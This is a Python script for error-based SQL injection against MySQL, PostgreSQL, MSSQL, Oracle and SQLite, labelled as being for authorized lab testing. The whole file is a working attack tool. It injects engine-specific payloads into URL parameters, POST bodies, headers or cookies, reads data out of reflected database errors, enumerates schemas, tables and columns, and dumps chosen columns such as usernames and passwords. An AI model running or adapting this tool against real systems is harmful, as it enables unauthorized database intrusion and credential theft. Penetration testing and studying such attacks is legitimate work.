#!/usr/bin/env python3
"""
Error-based SQLi, multi-engine and multi-lab. For authorized testing only.

Idea: wrap the data in two markers (SXS<data>EXE) inside a value the engine cannot
convert, and the app reflects that error. This does NOT depend on each lab's exact error
text: it is enough that the offending value is reflected somewhere.

Built for several labs:
  - GET or POST (--method / --data), with * marking the injection point
  - headers and cookie (--header / --cookie), Burp proxy (--proxy), insecure TLS (--insecure)
  - configurable break-out: --prefix (e.g. ' , or space for numeric), --op (OR/AND), --suffix (-- - / #)

Examples:
  python3 sqli_error_multi.py --engine sqlite --url 'http://127.0.0.1:8080/search?sku=*'
  python3 sqli_error_multi.py --engine mysql  --url 'http://host/item?id=1*' --prefix ' ' --table users --dumpcols user,pass
  python3 sqli_error_multi.py --engine mssql  --url http://host/login --method POST --data 'user=*&pass=x' --insecure
* marks the injection point; for string context keep the quote (--prefix '), for
numeric use a space (--prefix ' ') leaving the base value before the *.
"""
import requests, re, sys, argparse, html, json
from urllib.parse import quote
try: requests.packages.urllib3.disable_warnings()
except Exception: pass

S, E = "SXS", "EXE"                       # start/end markers around the data
RX = re.compile(S + r"(.*?)" + E, re.S)

# per-engine reflecting expression ({d} = text subquery, already chunked with substr).
# The markers are assembled by the database, so a page that echoes the payload back
# never contains them: only a real error message does.
S1, S2, E1, E2 = S[:2], S[2:], E[:2], E[2:]
REFLECT = {
    "mysql":    "extractvalue(1,concat(0x7e,'" + S1 + "','" + S2 + "',({d}),'" + E1 + "','" + E2 + "'))",
    "postgres": "1=CAST(('" + S1 + "'||'" + S2 + "'||({d})||'" + E1 + "'||'" + E2 + "') AS int)",
    "mssql":    "1=CONVERT(int,'" + S1 + "'+'" + S2 + "'+({d})+'" + E1 + "'+'" + E2 + "')",
    "oracle":   "1=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||'" + S1 + "'||'" + S2 + "'||({d})||'" + E1 + "'||'" + E2 + "'||CHR(62))) FROM dual)",
    "sqlite":   "json_extract('{}','" + S1 + "'||'" + S2 + "'||({d})||'" + E1 + "'||'" + E2 + "')",
}
SUBSTR = {"mssql": "substring(({e}),{o},{n})"}          # the rest use substr(...)
CHUNK  = {"mysql": 20}                                  # mysql: extractvalue ~32 chars; others large

QUERIES = {
  "mysql": {"version":"SELECT @@version","db":"SELECT database()",
    "schemas":"SELECT group_concat(schema_name SEPARATOR 0x0a) FROM information_schema.schemata",
    "tables":"SELECT group_concat(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE table_schema=database()",
    "tables_db":"SELECT group_concat(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE table_schema='{db}'",
    "cols":"SELECT group_concat(column_name SEPARATOR 0x0a) FROM information_schema.columns WHERE table_name='{t}'",
    "cols_db":"SELECT group_concat(column_name SEPARATOR 0x0a) FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{t}'",
    "dump":"SELECT group_concat({c} SEPARATOR 0x0a) FROM {t}",
    "dump_db":"SELECT group_concat({c} SEPARATOR 0x0a) FROM {db}.{t}"},
  "postgres": {"version":"SELECT version()","db":"SELECT current_database()",
    "schemas":"SELECT string_agg(schema_name,chr(10)) FROM information_schema.schemata",
    "tables":"SELECT string_agg(table_name,chr(10)) FROM information_schema.tables WHERE table_schema='public'",
    "tables_db":"SELECT string_agg(table_name,chr(10)) FROM information_schema.tables WHERE table_schema='{db}'",
    "cols":"SELECT string_agg(column_name,chr(10)) FROM information_schema.columns WHERE table_name='{t}'",
    "cols_db":"SELECT string_agg(column_name,chr(10)) FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{t}'",
    "dump":"SELECT string_agg({c},chr(10)) FROM {t}",
    "dump_db":"SELECT string_agg({c},chr(10)) FROM {db}.{t}"},
  "mssql": {"version":"SELECT @@version","db":"SELECT DB_NAME()",
    "schemas":"SELECT STRING_AGG(name,char(10)) FROM sys.databases",
    "tables":"SELECT STRING_AGG(table_name,char(10)) FROM information_schema.tables",
    "tables_db":"SELECT STRING_AGG(table_name,char(10)) FROM {db}.information_schema.tables",
    "cols":"SELECT STRING_AGG(column_name,char(10)) FROM information_schema.columns WHERE table_name='{t}'",
    "cols_db":"SELECT STRING_AGG(column_name,char(10)) FROM {db}.information_schema.columns WHERE table_name='{t}'",
    "dump":"SELECT STRING_AGG(CONCAT({c}),char(10)) FROM {t}",
    "dump_db":"SELECT STRING_AGG(CONCAT({c}),char(10)) FROM {db}..{t}"},
  "oracle": {"version":"SELECT banner FROM v$version WHERE rownum=1","db":"SELECT global_name FROM global_name",
    "schemas":"SELECT LISTAGG(username,chr(10)) WITHIN GROUP (ORDER BY username) FROM all_users",
    "tables":"SELECT LISTAGG(table_name,chr(10)) WITHIN GROUP (ORDER BY table_name) FROM user_tables",
    "tables_db":"SELECT LISTAGG(table_name,chr(10)) WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='{db}'",
    "cols":"SELECT LISTAGG(column_name,chr(10)) WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE table_name='{t}'",
    "cols_db":"SELECT LISTAGG(column_name,chr(10)) WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE owner='{db}' AND table_name='{t}'",
    "dump":"SELECT LISTAGG({c},chr(10)) WITHIN GROUP (ORDER BY rownum) FROM {t}",
    "dump_db":"SELECT LISTAGG({c},chr(10)) WITHIN GROUP (ORDER BY rownum) FROM {db}.{t}"},
  "sqlite": {"version":"SELECT sqlite_version()","db":"SELECT 'main'",
    "schemas":"SELECT group_concat(name,char(10)) FROM pragma_database_list",
    "tables":"SELECT group_concat(name,char(10)) FROM sqlite_master WHERE type='table'",
    "tables_db":"SELECT group_concat(name,char(10)) FROM sqlite_master WHERE type='table'",
    "cols":"SELECT group_concat(name,char(10)) FROM pragma_table_info('{t}')",
    "cols_db":"SELECT group_concat(name,char(10)) FROM pragma_table_info('{t}')",
    "dump":"SELECT group_concat({c},char(10)) FROM {t}",
    "dump_db":"SELECT group_concat({c},char(10)) FROM {t}"},
}

def headers_from(args):
    h = {}
    for item in (args.header or []):
        if ":" in item:
            k, v = item.split(":", 1); h[k.strip()] = v.strip()
    if args.cookie: h["Cookie"] = args.cookie
    return h

def body_encode(data, payload):
    """URL-encode for form bodies; JSON-escape when the body is JSON."""
    if data.lstrip()[:1] in ("{", "["):
        return json.dumps(payload)[1:-1]
    return quote(payload, safe="")

def send(args, payload):
    url, data, params = args.url, args.data, None
    if "*" in url:
        url = url.replace("*", quote(payload, safe=""))
    elif data and "*" in data:
        data = data.replace("*", body_encode(data, payload))
    elif data:
        data = re.sub(r'((^|&)' + re.escape(args.param) + r'=)[^&]*',
                      lambda m: m.group(1) + quote(payload, safe=""), data)
    else:
        params = {args.param: payload}
    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    r = requests.request(args.method, url, params=params,
                         data=(data if args.method.upper() != "GET" else None),
                         headers=headers_from(args), proxies=proxies,
                         verify=not args.insecure, timeout=args.timeout, allow_redirects=True)
    return html.unescape(r.text)

def chunk_expr(engine, text_sql, off, n):
    tpl = SUBSTR.get(engine, "substr(({e}),{o},{n})")
    return tpl.replace("{e}", text_sql).replace("{o}", str(off)).replace("{n}", str(n))

def leak_chunk(args, data_sql):
    reflect = REFLECT[args.engine].replace("{d}", data_sql)
    payload = " ".join(x for x in [args.prefix, args.op, reflect, args.suffix] if x).rstrip()
    body = send(args, payload)
    m = RX.search(body)
    if not m:
        sys.stderr.write("[!] no reflection: " + payload + "\n")
        sys.stderr.write("    " + " ".join(body.split())[:300] + "\n")
        return None
    return m.group(1)

def read(args, text_sql):
    out, off, n = "", 1, CHUNK.get(args.engine, 100)
    while True:
        part = leak_chunk(args, chunk_expr(args.engine, text_sql, off, n))
        if not part:
            break
        out += part
        if len(part) < n or len(out) > 200000:      # short chunk = end of data; the cap stops runaway loops
            break
        off += n
    return out

def join_cols(engine, cols):
    if engine == "mysql":  return ",0x3a,".join(cols)
    if engine == "mssql":  return ",':',".join(cols)
    return "||':'||".join(cols)

if __name__ == "__main__":
    ap = argparse.ArgumentParser(
        prog="sqli_error_multi.py",
        description="Error-based SQLi, multi-engine and multi-lab. Enumerates version, DB, databases/schemas, "
                    "tables and columns, and dumps data by reading the value reflected in the error.",
        epilog="Examples:\n"
               "  python3 sqli_error_multi.py --engine sqlite --url 'http://127.0.0.1:8080/search?sku=*'\n"
               "  python3 sqli_error_multi.py --engine mysql  --url 'http://host/item?id=1*' --prefix ' ' --table users --dumpcols user,pass\n"
               "  python3 sqli_error_multi.py --engine mssql  --url http://host/login --method POST --data 'user=*&pass=x'\n"
               "* in --url or --data = injection point (recommended). Without *, it injects in --param.",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--engine", required=True, choices=list(REFLECT.keys()), help="target DB engine")
    ap.add_argument("--url", required=True, help="target URL (may contain * as the injection point)")
    ap.add_argument("--param", default="sku", help="parameter to inject when no * is present (default: sku)")
    ap.add_argument("--method", default="GET", help="GET or POST (default: GET)")
    ap.add_argument("--data", help="POST body (may contain *)")
    ap.add_argument("--header", action="append", help="header 'K: V' (repeatable)")
    ap.add_argument("--cookie", help="full Cookie header")
    ap.add_argument("--proxy", help="proxy, e.g. http://127.0.0.1:8080 (Burp)")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification")
    ap.add_argument("--timeout", type=int, default=15, help="per-request timeout (default: 15)")
    ap.add_argument("--prefix", default="'", help="break-out before the payload (default: ' for string; numeric: ' ')")
    ap.add_argument("--op", default="OR", help="join operator: OR or AND (default: OR)")
    ap.add_argument("--suffix", default="-- -", help="closing comment (default: -- - ; or #)")
    ap.add_argument("--db", help="database/schema to enumerate (current one if omitted)")
    ap.add_argument("--table", help="table for columns / dump")
    ap.add_argument("--dumpcols", help="columns to dump, e.g. username,password")
    args = ap.parse_args()
    q = QUERIES[args.engine]
    DB = args.db.upper() if (args.db and args.engine == "oracle") else args.db
    T  = args.table.upper() if (args.table and args.engine == "oracle") else args.table

    def go(label, expr):
        print(f"\n=== {label} ==="); print(read(args, expr))

    go("version", q["version"]); go("current db", q["db"]); go("schemas/databases", q["schemas"])
    if args.db:
        go(f"tables in {args.db}", q["tables_db"].format(db=DB))
    else:
        go("tables (current db)", q["tables"])
    if args.table:
        if args.db: go(f"columns {args.db}.{args.table}", q["cols_db"].format(db=DB, t=T))
        else:       go(f"columns {args.table}", q["cols"].format(t=T))
        if args.dumpcols:
            c = join_cols(args.engine, [x.strip() for x in args.dumpcols.split(",")])
            if args.db: go(f"dump {args.db}.{args.table}", q["dump_db"].format(c=c, db=DB, t=T))
            else:       go(f"dump {args.table}", q["dump"].format(c=c, t=T))
